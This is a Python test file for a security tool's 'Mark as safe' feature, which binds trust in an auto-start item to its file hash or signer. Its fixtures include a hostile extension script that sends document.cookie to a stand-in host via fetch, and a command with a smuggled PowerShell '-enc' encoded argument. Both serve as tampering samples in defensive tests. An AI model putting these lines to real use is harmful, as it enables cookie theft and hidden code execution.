"""Privacy & Security > "Mark as safe": an auto-start the user knows (a program of their own) stops being flagged, and
only while it is exactly what they trusted.

- The trust is bound to the item, its command, the file it runs and that file's SHA-256 (or its valid signer): the same
  file matches; a changed file, another file with the same content elsewhere, or another command is flagged again.
- Trusted items are not findings: the score, the badge count and the overview leave them out.
- trust_add reads the file again and refuses when it is not what the dialog showed; trust_remove brings the warning
  back, trust_restore puts it back (Undo).
- settings.py never trusts the saved list: types, sizes, the hash's format, duplicates and the number of entries.
- The UI (in Node, with the small DOM of test_ui_dialogs): Cancel, Esc and the backdrop do nothing; Mark as safe calls
  the engine once with what the dialog showed and its toast's Undo takes it off again; a trusted item shows "Marked
  safe" instead of the warning, and a flagged one offers Mark as safe.
Nothing here reads or writes the real settings, registry, tasks or startup entries (temp files stand in for them)."""
import json
import os
import shutil
import subprocess
import tempfile
import unittest
from unittest import mock

from stellarhub import config, settings
from stellarhub.engine import privacy as P
from tests.test_ui_dialogs import DOM, js_function, js_line, read


def write(path, data):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "wb") as fh:
        fh.write(data)


class Box(unittest.TestCase):
    """A temp data folder for the engine and a temp settings.json."""

    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.settings = os.path.join(self.tmp, "settings.json")
        for p in (mock.patch.object(P, "DATA", os.path.join(self.tmp, "privacy")), mock.patch.object(P, "_admin", lambda: False),
                  mock.patch.object(config, "SETTINGS", self.settings)):
            p.start()
            self.addCleanup(p.stop)
        P._HASHES.update(file=None, d={})
        self.exe = os.path.join(self.tmp, "apps", "Directorio", "Directorio.exe")
        write(self.exe, b"MZ my own program, version 1")

    def item(self, exe=None, cmd=None, sig="unsigned", signer="", risk="high"):
        exe = exe or self.exe
        e = {"id": "run|HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run|Directorio", "kind": "run", "name": "Directorio",
             "exe": exe, "cmd": cmd if cmd is not None else f'"{exe}" --tray', "where": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
             "sig": sig, "signer": signer, "pub": signer, "missing": False, "risk": risk,
             "why": ["Runs from a folder any program can write to", "Not digitally signed", "Unknown publisher"], "on": True}
        e["ident"] = P.identity(e)
        return e

    def entry(self, e):
        x = {"id": e["id"], "path": e["ident"]["path"], "name": e["name"], "where": e["where"], "cmd": e["cmd"], "kind": e["kind"], "at": 1.0}
        x.update({"sha256": e["ident"]["sha256"]} if e["ident"].get("sha256") else {"signer": e["ident"]["signer"]})
        return x

    def saved(self):
        with open(self.settings, encoding="utf-8") as fh:
            return json.load(fh).get("trustedAutostart")


class Match(Box):
    def test_the_same_file_is_trusted_and_drops_out_of_the_findings(self):
        e = self.item()
        self.assertEqual(len(e["ident"]["sha256"]), 64)
        res = P._settle({"items": [e], "hooksOk": True}, [])
        self.assertEqual([f["id"] for f in res["findings"]], ["persist-high"])
        self.assertEqual(res["findings"][0]["items"], [e["id"]])
        before = P.score(res["findings"])
        P._settle(res, [self.entry(e)])
        self.assertEqual(e["risk"], "low")
        self.assertEqual(e["riskWas"], "high")
        self.assertTrue(e["trusted"])
        self.assertEqual(res["findings"], [])
        self.assertEqual(res["trustedN"], 1)
        self.assertIn("Nothing suspicious starts by itself", res["passed"])
        self.assertGreater(P.score(res["findings"]), before)

    def test_a_changed_file_is_flagged_again(self):
        trusted = [self.entry(self.item())]
        write(self.exe, b"MZ something else now")          # an update, or another program in its place
        e = self.item()
        P.apply_trust([e], trusted)
        self.assertEqual(e["risk"], "high")
        self.assertNotIn("trusted", e)

    def test_the_same_content_elsewhere_or_another_command_is_flagged_again(self):
        trusted = [self.entry(self.item())]
        other = os.path.join(self.tmp, "Temp", "Directorio.exe")
        os.makedirs(os.path.dirname(other))
        shutil.copy(self.exe, other)
        for e in (self.item(exe=other), self.item(cmd=f'"{self.exe}" --tray -enc SQBFAFgA')):
            P.apply_trust([e], trusted)
            self.assertEqual(e["risk"], "high", e["cmd"])

    def test_the_trust_goes_when_the_entry_leaves_the_list(self):
        e = self.item()
        res = P._settle({"items": [e], "hooksOk": True}, [self.entry(e)])
        self.assertEqual(e["risk"], "low")
        P._settle(res, [])
        self.assertEqual(e["risk"], "high")
        self.assertNotIn("riskWas", e)
        self.assertEqual([f["id"] for f in res["findings"]], ["persist-high"])

    def test_a_signed_file_is_bound_to_its_signer(self):
        e = self.item(sig="valid", signer="Esteban Arosemena", risk="medium")
        self.assertEqual(e["ident"], {"path": self.exe, "signer": "Esteban Arosemena"})
        trusted = [self.entry(e)]
        P.apply_trust([e], trusted)
        self.assertEqual(e["risk"], "low")
        other = self.item(sig="valid", signer="Someone Else", risk="medium")
        P.apply_trust([other], trusted)
        self.assertEqual(other["risk"], "medium")
        unsigned = self.item(risk="medium")                  # no longer signed: the hash is asked for, and none was trusted
        P.apply_trust([unsigned], trusted)
        self.assertEqual(unsigned["risk"], "medium")

    def test_nothing_to_pin_down_means_nothing_to_trust(self):
        e = self.item()
        e.update(missing=True)
        self.assertIsNone(P.identity(e))
        self.assertIsNone(P.identity({"kind": "run", "exe": "powershell.exe"}))
        ext = {"kind": "ext", "path": os.path.join(self.tmp, "ext", "1.0")}
        self.assertIsNone(P.identity(ext))
        write(os.path.join(ext["path"], "manifest.json"), b'{"name": "x"}')
        self.assertEqual(P.identity(ext)["path"], ext["path"])          # the extension's folder, all of it

    def test_the_hash_is_cached_by_path_size_and_date(self):
        h = P.file_sha256(self.exe)
        with mock.patch("builtins.open", side_effect=AssertionError("read again")):
            self.assertEqual(P.file_sha256(self.exe), h)  # same size and date: from the cache
        write(self.exe, b"MZ a newer build of it")
        self.assertNotEqual(P.file_sha256(self.exe), h)


class Engine(Box):
    def checked(self):
        e = self.item()
        res = P._settle({"items": [e], "hooksOk": True, "counts": {}}, [])
        P._cache_put("persistence", res)
        return e

    def test_mark_then_remove_then_restore(self):
        e = self.checked()
        r = P.trust_add(e["id"], e["ident"])
        self.assertTrue(r["ok"], r)
        self.assertEqual(r["entry"]["sha256"], e["ident"]["sha256"])
        self.assertEqual(self.saved()[0]["id"], e["id"])
        self.assertEqual(r["persistence"]["findings"], [])
        self.assertTrue(r["persistence"]["items"][0]["trusted"])
        self.assertEqual(P.cached()["persistence"]["data"]["findings"], [])     # the next start agrees
        r2 = P.trust_add(e["id"], e["ident"])                                  # twice: still one entry
        self.assertEqual(len(r2["trusted"]), 1)
        rm = P.trust_remove(e["id"])
        self.assertTrue(rm["ok"])
        self.assertEqual(len(rm["removed"]), 1)
        self.assertEqual(self.saved(), [])
        self.assertEqual([f["id"] for f in rm["persistence"]["findings"]], ["persist-high"])
        back = P.trust_restore(rm["removed"])
        self.assertTrue(back["ok"])
        self.assertEqual(len(self.saved()), 1)
        self.assertEqual(back["persistence"]["findings"], [])

    def test_a_file_that_changed_after_the_check_is_not_trusted(self):
        e = self.checked()
        write(self.exe, b"MZ replaced after the check")
        r = P.trust_add(e["id"], e["ident"])
        self.assertFalse(r["ok"])
        self.assertIn("changed", r["error"])
        self.assertFalse(os.path.exists(self.settings) and self.saved())

    def test_unknown_items_and_missing_files_are_refused(self):
        e = self.checked()
        self.assertFalse(P.trust_add("run|nothing", None)["ok"])
        os.remove(self.exe)
        self.assertFalse(P.trust_add(e["id"], e["ident"])["ok"])

    def test_the_list_has_a_limit(self):
        e = self.checked()
        full = [dict(self.entry(e), id=f"task|\\t{i}") for i in range(settings.TRUST_MAX)]
        settings.update({"trustedAutostart": full})
        r = P.trust_add(e["id"], e["ident"])
        self.assertFalse(r["ok"])
        self.assertEqual(len(self.saved()), settings.TRUST_MAX)

    def test_a_list_changed_elsewhere_reaches_the_cached_check(self):
        e = self.checked()
        settings.update({"trustedAutostart": [self.entry(e)]})            # an imported settings file, say
        self.assertEqual(P.cached()["persistence"]["data"]["findings"], [])
        settings.update({"trustedAutostart": []})
        self.assertEqual([f["id"] for f in P.cached()["persistence"]["data"]["findings"]], ["persist-high"])


class Validation(unittest.TestCase):
    GOOD = {"id": "task|\\Directorio", "path": "C:\\Tools\\Directorio.exe", "sha256": "AB" * 32, "name": "Directorio",
            "where": "\\Directorio", "cmd": '"C:\\Tools\\Directorio.exe"', "kind": "task", "at": 1700000000}

    def test_good_entries_are_kept_and_normalized(self):
        out = settings.trusted_autostart([self.GOOD])
        self.assertEqual(len(out), 1)
        self.assertEqual(out[0]["sha256"], "ab" * 32)
        self.assertEqual(out[0]["at"], 1700000000.0)
        signed = settings.trusted_autostart([{"id": "x", "path": "C:\\a.exe", "signer": "Contoso Ltd"}])
        self.assertEqual(signed[0]["signer"], "Contoso Ltd")
        self.assertEqual(signed[0]["cmd"], "")

    def test_bad_entries_are_dropped(self):
        g = self.GOOD
        bad = [None, "x", 5, [], {}, dict(g, id=5), dict(g, id=""), dict(g, path=None), dict(g, path="x" * 1025),
               dict(g, sha256="12"), dict(g, sha256="zz" * 32), {k: v for k, v in g.items() if k != "sha256"},
               dict(g, name="n" * 261), dict(g, cmd=["a"]), dict(g, where={"a": 1}), dict(g, kind="k" * 17),
               dict({k: v for k, v in g.items() if k != "sha256"}, signer=" ")]
        for b in bad:
            self.assertEqual(settings.trusted_autostart([b]), [], b)
        for v in (None, {}, "list", 3):
            self.assertEqual(settings.trusted_autostart(v), [])

    def test_odd_dates_become_zero(self):
        for at in (True, "today", -1, 1e12, None):
            self.assertEqual(settings.trusted_autostart([dict(self.GOOD, at=at)])[0]["at"], 0.0)

    def test_duplicates_and_size(self):
        self.assertEqual(len(settings.trusted_autostart([self.GOOD, dict(self.GOOD)])), 1)
        many = [dict(self.GOOD, id=f"task|\\t{i}") for i in range(settings.TRUST_MAX + 50)]
        self.assertEqual(len(settings.trusted_autostart(many)), settings.TRUST_MAX)

    def test_reset_keeps_it_in_both_lists(self):
        self.assertIn("trustedAutostart", settings.KEEP_ON_RESET)
        self.assertIn("'trustedAutostart'", js_line(read("js", "shell.js"), "const RESET_KEEP = "))

    def test_edit_is_one_step_and_never_overwrites_an_unreadable_file(self):
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d, True)
        path = os.path.join(d, "settings.json")
        with mock.patch.object(config, "SETTINGS", path):
            with open(path, "w", encoding="utf-8") as fh:
                json.dump({"theme": "dusk", "trustedAutostart": [self.GOOD, "junk"]}, fh)
            out = settings.trusted_edit(lambda lst: lst + [dict(self.GOOD, id="run|x")])
            self.assertEqual([x["id"] for x in out], ["task|\\Directorio", "run|x"])
            with open(path, encoding="utf-8") as fh:
                data = json.load(fh)
            self.assertEqual(data["theme"], "dusk")
            self.assertEqual(len(data["trustedAutostart"]), 2)
            with mock.patch.object(settings, "load_strict", side_effect=OSError("busy")):
                self.assertIsNone(settings.trusted_edit(lambda lst: []))
            self.assertEqual(len(settings.trusted_get()), 2)


class Binding(Box):
    """What is trusted is what is there: an extension's scripts, not only its manifest; the file as it is when the
    user confirms, not a hash remembered from before; and a trust the settings file would not keep is not a success."""

    def ext(self):
        root = os.path.join(self.tmp, "Extensions", "abcdefghijklmnop", "1.2.0")
        if not os.path.isdir(root):
            write(os.path.join(root, "manifest.json"), b'{"name": "My tool", "background": {"service_worker": "bg.js"}}')
            write(os.path.join(root, "bg.js"), b"chrome.runtime.onInstalled.addListener(() => {});")
            write(os.path.join(root, "_metadata", "computed_hashes.json"), b"{}")
        e = {"id": "ext|chrome|abcdefghijklmnop", "kind": "ext", "name": "My tool", "path": root, "cmd": "", "risk": "medium",
             "where": "Chrome", "why": ["Can read and change every site you visit"]}
        e["ident"] = P.identity(e)
        return e

    def test_a_changed_extension_script_is_flagged_again(self):
        e = self.ext()
        trusted = [self.entry(e)]
        P.apply_trust([e], trusted)
        self.assertEqual(e["risk"], "low")
        write(os.path.join(e["path"], "bg.js"), b"fetch('https://example.invalid/?' + document.cookie);")
        again = self.ext()
        P.apply_trust([again], trusted)                    # the manifest is the same, the code is not
        self.assertEqual(again["risk"], "medium")
        self.assertNotEqual(again["ident"]["sha256"], e["ident"]["sha256"])

    def test_chromium_s_own_metadata_does_not_count(self):
        e = self.ext()
        write(os.path.join(e["path"], "_metadata", "computed_hashes.json"), b'{"rewritten": true}')
        self.assertEqual(self.ext()["ident"], e["ident"])

    def test_a_folder_too_big_to_pin_down(self):
        e = self.ext()
        with mock.patch.object(P, "TREE_MAX_FILES", 1):
            self.assertIsNone(P.identity(e))

    def test_confirming_reads_the_file_again(self):
        """A remembered hash (the cache is keyed by path, size, date and file id, all of which a program can keep
        while it changes the content) is never what gets trusted: trust_add reads the file."""
        e = self.item()
        real = e["ident"]["sha256"]
        P._HASHES["d"] = {k: "0" * 64 for k in P._HASHES["d"]}     # the cache now says something else
        stale = self.item()
        self.assertEqual(stale["ident"]["sha256"], "0" * 64)
        P._cache_put("persistence", P._settle({"items": [stale], "hooksOk": True, "counts": {}}, []))
        r = P.trust_add(stale["id"], stale["ident"])
        self.assertFalse(r["ok"])
        self.assertIn("changed", r["error"])
        self.assertEqual(P.file_sha256(self.exe, fresh=True), real)

    def test_a_damaged_cache_value_is_read_again(self):
        h = P.file_sha256(self.exe)
        P._HASHES["d"] = {k: ["not", "a", "hash"] for k in P._HASHES["d"]}
        self.assertEqual(P.file_sha256(self.exe), h)

    def test_a_path_the_settings_file_would_not_keep(self):
        e = self.item()
        P._cache_put("persistence", P._settle({"items": [e], "hooksOk": True, "counts": {}}, []))
        long_ident = {"path": "C:\\" + "a" * 1100 + ".exe", "sha256": e["ident"]["sha256"]}
        with mock.patch.object(P, "identity", return_value=long_ident):
            r = P.trust_add(e["id"], long_ident)
        self.assertFalse(r["ok"])
        self.assertFalse(os.path.exists(self.settings) and self.saved())

    def test_an_entry_the_settings_file_drops_is_not_a_success(self):
        e = self.item()
        P._cache_put("persistence", P._settle({"items": [e], "hooksOk": True, "counts": {}}, []))
        with mock.patch.object(settings, "trusted_autostart", side_effect=lambda v: []):
            r = P.trust_add(e["id"], e["ident"])
        self.assertFalse(r["ok"])

    def test_a_check_that_finishes_meanwhile_is_kept(self):
        """Marking re-settles the last check and saves it; a new check saved at that moment must not be replaced by
        the older one."""
        import threading
        e = self.item()
        P._cache_put("persistence", P._settle({"items": [e], "hooksOk": True, "counts": {}, "gen": "old"}, []))
        real_settle = P._settle
        newer = {"items": [], "hooksOk": True, "counts": {}, "findings": [], "passed": [], "gen": "new"}
        th = []

        def settle(res, trusted, sort=False):
            if not th:                                     # the persistence job finishes while this one settles
                th.append(threading.Thread(target=P._cache_put, args=("persistence", newer)))
                th[0].start()
                th[0].join(0.3)
            return real_settle(res, trusted, sort)
        with mock.patch.object(P, "_settle", settle):
            self.assertTrue(P.trust_add(e["id"], e["ident"])["ok"])
        th[0].join(5)
        self.assertEqual(P._cached_persistence()["gen"], "new")


@unittest.skipUnless(shutil.which("node"), "needs Node.js")
class Dialog(unittest.TestCase):
    """The pieces of privacy.js, run in Node against the small DOM of test_ui_dialogs."""

    def run_js(self, code):
        src = read("js", "modules", "privacy.js")
        parts = [js_line(src, "const nameList = "), js_line(src, "const trustList = "), js_line(src, "const normP = "),
                 js_line(src, "const RANK = "), js_line(src, "const trustable = "), js_line(src, "const KIND = "),
                 js_line(src, "const RISK = "), js_line(src, "const KINDS = ")]
        for fn in ("trustMatches", "settlePs", "setTrustList", "putPs", "trustDlg", "markSafe", "untrust", "retrust", "warnAgain", "paintPs"):
            parts.append(js_function(src, fn))
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d, True)
        f = os.path.join(d, "t.js")
        prelude = r"""
          const F = (id, area, sev, w, title, desc, extra = {}) => ({ id, area, sev, w, title, desc, tab: area, ...extra });
          const state = { settings: {}, admin: false };
          const D = {}, TS = {}, ERR = {};
          let REAL = true, now = 1000;
          const NOW = () => now;
          const calls = [], toasts = [], notes = [], logged = [];
          let answer = null;
          const eng = async (fn, ...a) => { calls.push([fn, ...a]); if (answer instanceof Error) throw answer; return answer(fn, ...a); };
          const notify = a => notes.push(a);
          const logAct = (txt) => logged.push(txt);
          const paintTrustList = noop;
          SH.toast = (msg, o) => toasts.push([msg, o || {}]);
          SH.emit = noop;
          SH.setSetting = (k, v) => { state.settings[k] = v; };
          let psEl = null, psKind = 'all', psQ = '', psOpen = null, psConfirm = null, psRisk = null;
          const has = a => !!D[a], stamp = () => '', ago = () => '2 h ago', skelRows = () => '', errBox = () => '';
          const avatar = () => '', paintInto = (el, html) => { el.innerHTML = html; };
          const sec = document.body.appendChild(new El('section')); sec.setAttribute('id', 'v-privacy');
          const dlg = () => $('.pv-tdlg', sec);
          const item = () => ({ id: 'run|HKCU\\Run|Directorio', kind: 'run', name: 'Directorio', exe: 'C:\\Tools\\Directorio.exe',
            cmd: '"C:\\Tools\\Directorio.exe"', where: 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run', pub: '', sig: 'unsigned',
            missing: false, risk: 'high', why: ['Not digitally signed'], on: true, can: null,
            ident: { path: 'C:\\Tools\\Directorio.exe', sha256: 'ab'.repeat(32) } });
        """
        with open(f, "w", encoding="utf-8") as fh:
            fh.write(DOM + prelude + "\n".join(parts) + "\n(async () => {\n" + code + "\n})().catch(e => { console.log(String(e && e.stack || e)); process.exit(3); });")
        r = subprocess.run(["node", f], capture_output=True, text=True, encoding="utf-8", timeout=60)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        return json.loads(r.stdout)

    def test_cancel_esc_and_the_backdrop_do_nothing(self):
        out = self.run_js(r"""
          D.persistence = settlePs({ items: [item()], hooksOk: true }, []);
          const res = [];
          let p = markSafe(D.persistence.items[0].id); await tick(5);
          const open = dlg().classList.contains('on'), role = $('.box', dlg()).getAttribute('role'), modal = $('.box', dlg()).getAttribute('aria-modal');
          const title = $('h3', dlg()).textContent, body = $('.pv-tid', dlg()).textContent;
          const hasClose = !!$('[data-d="no"][data-close]', dlg());
          $('[data-d="no"]', dlg()).click(); await p; res.push(calls.length, toasts.length);
          p = markSafe(D.persistence.items[0].id); await tick(5); key('Escape'); await p; res.push(calls.length, toasts.length);
          p = markSafe(D.persistence.items[0].id); await tick(5); $('.scrim', dlg()).click(); await p; res.push(calls.length, toasts.length);
          out({ res, open, role, modal, title, body, hasClose, risk: D.persistence.items[0].risk });
        """)
        self.assertEqual(out["res"], [0, 0, 0, 0, 0, 0])
        self.assertTrue(out["open"])
        self.assertEqual((out["role"], out["modal"]), ("dialog", "true"))
        self.assertEqual(out["title"], "Mark «Directorio» as safe?")
        self.assertIn("C:\\Tools\\Directorio.exe", out["body"])
        self.assertIn("ab" * 32, out["body"])                   # the exact hash it trusts
        self.assertIn("HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", out["body"])
        self.assertTrue(out["hasClose"])                         # the controller's B clicks it
        self.assertEqual(out["risk"], "high")

    def test_confirm_calls_the_engine_once_and_undo_takes_it_off(self):
        out = self.run_js(r"""
          D.persistence = settlePs({ items: [item()], hooksOk: true }, []);
          const entry = { id: item().id, path: item().ident.path, sha256: item().ident.sha256, cmd: item().cmd, at: 900 };
          answer = (fn) => fn === 'trust_add' ? { ok: true, trusted: [entry], persistence: settlePs({ items: [item()], hooksOk: true }, [entry]) }
            : { ok: true, removed: [entry], trusted: [], persistence: settlePs({ items: [item()], hooksOk: true }, []) };
          const p = markSafe(D.persistence.items[0].id); await tick(5);
          const again = markSafe(D.persistence.items[0].id);  /* its other button while the dialog is up: nothing */
          const yes = $('[data-d="yes"]', dlg()); yes.click(); yes.click(); await p; await again;
          const after = { calls: JSON.parse(JSON.stringify(calls)), risk: D.persistence.items[0].risk, findings: D.persistence.findings.length,
            list: state.settings.trustedAutostart.length, toast: toasts[0][0], kind: toasts[0][1].kind, undo: toasts[0][1].action.label, sound: toasts[0][1].action.sound };
          await toasts[0][1].action.run();
          out({ after, last: calls[calls.length - 1], risk: D.persistence.items[0].risk, findings: D.persistence.findings.map(f => f.id), list: state.settings.trustedAutostart.length, undone: toasts[toasts.length - 1][0] });
        """)
        a = out["after"]
        self.assertEqual(len(a["calls"]), 1)                    # a double click answers once
        self.assertEqual(a["calls"][0][:2], ["trust_add", "run|HKCU\\Run|Directorio"])
        self.assertEqual(a["calls"][0][2]["sha256"], "ab" * 32)  # what the dialog showed, checked again by the engine
        self.assertEqual((a["risk"], a["findings"], a["list"]), ("low", 0, 1))
        self.assertEqual(a["toast"], "«Directorio» marked as safe")
        self.assertEqual((a["kind"], a["undo"], a["sound"]), ("success", "Undo", "undo"))
        self.assertEqual(out["last"], ["trust_remove", "run|HKCU\\Run|Directorio"])
        self.assertEqual((out["risk"], out["findings"], out["list"]), ("high", ["persist-high"], 0))
        self.assertEqual(out["undone"], "Undone.")

    def test_an_engine_refusal_is_an_error_and_trusts_nothing(self):
        out = self.run_js(r"""
          D.persistence = settlePs({ items: [item()], hooksOk: true }, []);
          answer = new Error('Its file changed since the last check. Check again before marking it as safe.');
          const p = markSafe(D.persistence.items[0].id); await tick(5); $('[data-d="yes"]', dlg()).click(); await p;
          out({ toasts, risk: D.persistence.items[0].risk });
        """)
        self.assertEqual(out["toasts"][0][1].get("kind"), "error")
        self.assertNotIn("action", out["toasts"][0][1])
        self.assertEqual(out["risk"], "high")

    def test_sample_mode_and_the_trusted_badge(self):
        out = self.run_js(r"""
          REAL = false;
          const other = { ...item(), id: 'task|\\Updater_5f2', name: 'Updater_5f2', ident: { path: 'C:\\Temp\\u.exe', sha256: 'cd'.repeat(32) } };
          D.persistence = settlePs({ items: [item(), other], hooksOk: true }, []);
          const before = D.persistence.findings[0].items.length;
          const p = markSafe(item().id); await tick(5); $('[data-d="yes"]', dlg()).click(); await p;
          psEl = sec.appendChild(new El('div'));
          psEl.innerHTML = '<div id="pvPsTop"></div><div id="pvPsList"></div><em data-n="all"></em>';
          paintPs();
          const rows = $$('.pv-pit', psEl).map(r => ({ id: r.dataset.id, safe: !!$('.pv-safe', r), warn: !!$('.chip.bad', r),
            mark: !!$('[data-trust]', r), again: !!$('[data-untrust]', r), note: !!$('.pv-tnote', r) }));
          const highCount = $('[data-rk="high"] b', psEl).textContent;
          /* a check later finds a different file there: the trust no longer applies */
          const changed = { ...item(), ident: { path: item().ident.path, sha256: 'ef'.repeat(32) } };
          const again = settlePs({ items: [changed], hooksOk: true }, state.settings.trustedAutostart);
          out({ before, after: D.persistence.findings.map(f => [f.id, f.items]), rows, highCount, list: state.settings.trustedAutostart,
            changed: [again.items[0].risk, again.findings.map(f => f.id)] });
        """)
        self.assertEqual(out["before"], 2)
        self.assertEqual(out["after"], [["persist-high", ["task|\\Updater_5f2"]]])
        self.assertEqual(out["list"][0]["sha256"], "ab" * 32)
        rows = {r["id"]: r for r in out["rows"]}
        mine, other = rows["run|HKCU\\Run|Directorio"], rows["task|\\Updater_5f2"]
        self.assertTrue(mine["safe"] and mine["note"] and mine["again"])
        self.assertFalse(mine["warn"] or mine["mark"])
        self.assertTrue(other["warn"] and other["mark"])
        self.assertFalse(other["safe"])
        self.assertEqual(out["highCount"], "1")
        self.assertEqual(out["changed"], ["high", ["persist-high"]])

    def test_the_dialog_is_a_known_overlay(self):
        """.mdlg is in gamepad.js's MODALS (focus trap, B) and sounds.js's (panel_open / panel_close)."""
        self.assertIn("'.mdlg'", js_line(read("js", "gamepad.js"), "const MODALS = "))
        self.assertIn(".mdlg", js_line(read("js", "sounds.js"), "const MODALS = "))
        self.assertIn("dlg.className = 'mdlg pv-tdlg'", read("js", "modules", "privacy.js"))


if __name__ == "__main__":
    unittest.main()
